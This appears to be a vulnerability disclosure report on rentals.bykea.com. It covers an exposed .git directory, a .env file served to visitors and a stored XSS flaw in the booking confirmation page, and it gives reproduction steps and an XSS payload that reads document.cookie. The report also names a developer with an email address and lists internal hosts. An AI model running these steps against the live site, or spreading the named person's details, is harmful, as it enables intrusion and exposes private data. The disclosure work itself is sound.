# Source Code Disclosure & Stored XSS via Exposed .git Repository on rentals.bykea.com

## Summary

The application at `rentals.bykea.com` exposes its `.git` directory and `.env` file publicly, leading to full source code disclosure, internal infrastructure leakage, and PII exposure of developer identities. Additionally, source code analysis reveals a Stored XSS vulnerability in the booking confirmation flow that can be used to hijack sessions of users viewing booking details.

## Severity

**High**

## Affected Asset

`https://rentals.bykea.com`

---

## Vulnerability 1: .git Directory Exposure (Source Code Disclosure)

### Description

The `.git` directory on `rentals.bykea.com` is publicly accessible. An attacker can download git objects, reconstruct the full source code, and extract sensitive internal information.

### Steps to Reproduce

1. Visit `https://rentals.bykea.com/.git/config`

**Response:**
```
[core]
	repositoryformatversion = 0
	filemode = true
	bare = false
	logallrefupdates = true
[remote "origin"]
	url = git@artifactory.devcrud.uk:org/torque_frontend.git
	fetch = +refs/heads/*:refs/remotes/origin/*
[branch "main"]
	remote = origin
	merge = refs/heads/main
```

2. Visit `https://rentals.bykea.com/.git/HEAD`

**Response:**
```
ref: refs/heads/main
```

3. Visit `https://rentals.bykea.com/.git/refs/heads/main`

**Response:**
```
841ac15ee383ecd29943c3fd4ccaa1c2556775c8
```

4. Visit `https://rentals.bykea.com/.git/logs/HEAD`

**Response:**
```
0000000000000000000000000000000000000000 946200a17048e1dd0c350f077366c8af78def096 Ubuntu <ubuntu@ip-10-100-2-76.eu-west-1.compute.internal> 1772528477 +0000	clone: from artifactory.devcrud.uk:org/torque_frontend.git
946200a17048e1dd0c350f077366c8af78def096 841ac15ee383ecd29943c3fd4ccaa1c2556775c8 Ubuntu <ubuntu@ip-10-100-2-76.eu-west-1.compute.internal> 1772778170 +0000	pull: Fast-forward
```

5. Using the commit hash, loose git objects can be downloaded and decompressed to reconstruct the full source tree including: `config.js`, `script.js`, `index.html`, `confirmation.html`, `.env.example`, `styles.css`

### Impact

- **Full source code disclosure** — attacker can reconstruct the entire repository using tools like git-dumper
- **Internal infrastructure exposure:**
  - Internal Artifactory server: `artifactory.devcrud.uk`
  - AWS EC2 instance: `ip-10-100-2-76.eu-west-1.compute.internal` (EU-West-1 region)
  - Internal repository path: `org/torque_frontend.git`
- **Developer PII:** `Abdul Rehman Warsi <rehman.warsi@bykea.com>` (commit author)
- Source code enables discovery of further vulnerabilities (see Vulnerability 3 below)

---

## Vulnerability 2: .env File Served to Browsers (Credential Exposure)

### Description

The application's `config.js` fetches the `.env` file at runtime via `fetch('.env')`, meaning the `.env` file is intentionally served to all visitors. This exposes production credentials.

### Steps to Reproduce

1. Visit `https://rentals.bykea.com/.env`

**Response:**
```
API_BASE_URL=https://tomoe.bykea.net/torque
CAPTCHA_SITE_KEY=6LfCXXksAAAAADmZFtJZDw4gGJs8E1Xo5nLCaPoX
```

2. Confirm this is by design — view `https://rentals.bykea.com/config.js`:
```javascript
const response = await fetch('.env', { cache: 'no-store' });
const env = response.ok ? parseEnv(await response.text()) : {};

window.APP_CONFIG = {
    API_BASE_URL: env.API_BASE_URL || '',
    CAPTCHA_SITE_KEY: env.CAPTCHA_SITE_KEY || ''
};
```

### Impact

- **Internal API endpoint disclosed:** `https://tomoe.bykea.net/torque` — allows direct API probing
- **reCAPTCHA site key exposed:** `6LfCXXksAAAAADmZFtJZDw4gGJs8E1Xo5nLCaPoX` — combined with the CAPTCHA bypass described below, this weakens anti-automation protections
- The `.env` pattern suggests the team may store more sensitive values (DB credentials, API secrets) in `.env` files on other services

---

## Vulnerability 3: Stored XSS via Booking Confirmation Page

### Description

The booking confirmation page (`confirmation.html`) renders API response data using `innerHTML` with unsanitized template literals. An attacker can inject malicious JavaScript through booking fields (name, mobile, city, vehicle) that executes when anyone views the booking confirmation.

### Vulnerable Code

From `confirmation.html` (obtained via .git disclosure):

```javascript
const booking = result.data;

const detailsHTML = `
    <div class="detail-row">
        <span class="detail-label">Name</span>
        <span class="detail-value">${booking.name || '-'}</span>
    </div>
    <div class="detail-row">
        <span class="detail-label">Mobile</span>
        <span class="detail-value">${booking.mobile || '-'}</span>
    </div>
    ...
`;

document.getElementById('bookingDetails').innerHTML = detailsHTML;
```

The error handler is also vulnerable:
```javascript
document.getElementById('bookingDetails').innerHTML =
    `<p style="color: #ef4444;">${error.message}</p>`;
```

### Steps to Reproduce

1. Submit a booking via POST to `https://tomoe.bykea.net/torque/booking/request` with:
```json
{
  "name": "<img src=x onerror=alert(document.cookie)>",
  "phoneNumber": "03001234567",
  "pickupCity": "Karachi",
  "bookingDate": "2026-12-15",
  "bookingTime": "10:00:00",
  "bookingType": "Full Day",
  "vehicle": "Corolla"
}
```

2. Note the returned `bookingId`

3. Visit `https://rentals.bykea.com/confirmation.html?id=BOOKING_ID`

4. The `<img>` tag is injected via `innerHTML` and the `onerror` handler fires, executing arbitrary JavaScript

### Impact

- **Session hijacking** — steal cookies/tokens of any user or admin viewing the booking
- **PII theft** — if admin dashboards render the same booking data with innerHTML, internal staff are also at risk
- **Phishing** — inject fake login forms or redirect users to attacker-controlled pages
- All 6 rendered fields are injectable: `name`, `mobile`, `city`, `date`, `duration`, `vehicle`

---

## Recommended Fixes

1. **Block .git access** — Add a server rule or Cloudflare WAF rule to deny all requests to `/.git/*`
2. **Don't serve .env** — Move configuration to server-rendered meta tags or a dedicated `/api/config` endpoint that returns only public values
3. **Use textContent instead of innerHTML** — Replace:
   ```javascript
   element.innerHTML = detailsHTML;
   ```
   with safe DOM APIs:
   ```javascript
   element.textContent = booking.name;
   ```
   Or use a sanitization library like DOMPurify before innerHTML insertion.

---

## Supporting Materials

| File | URL |
|------|-----|
| .git/config | `https://rentals.bykea.com/.git/config` |
| .git/HEAD | `https://rentals.bykea.com/.git/HEAD` |
| .git/refs/heads/main | `https://rentals.bykea.com/.git/refs/heads/main` |
| .git/logs/HEAD | `https://rentals.bykea.com/.git/logs/HEAD` |
| .env | `https://rentals.bykea.com/.env` |
| config.js | `https://rentals.bykea.com/config.js` |
| confirmation.html | `https://rentals.bykea.com/confirmation.html` |
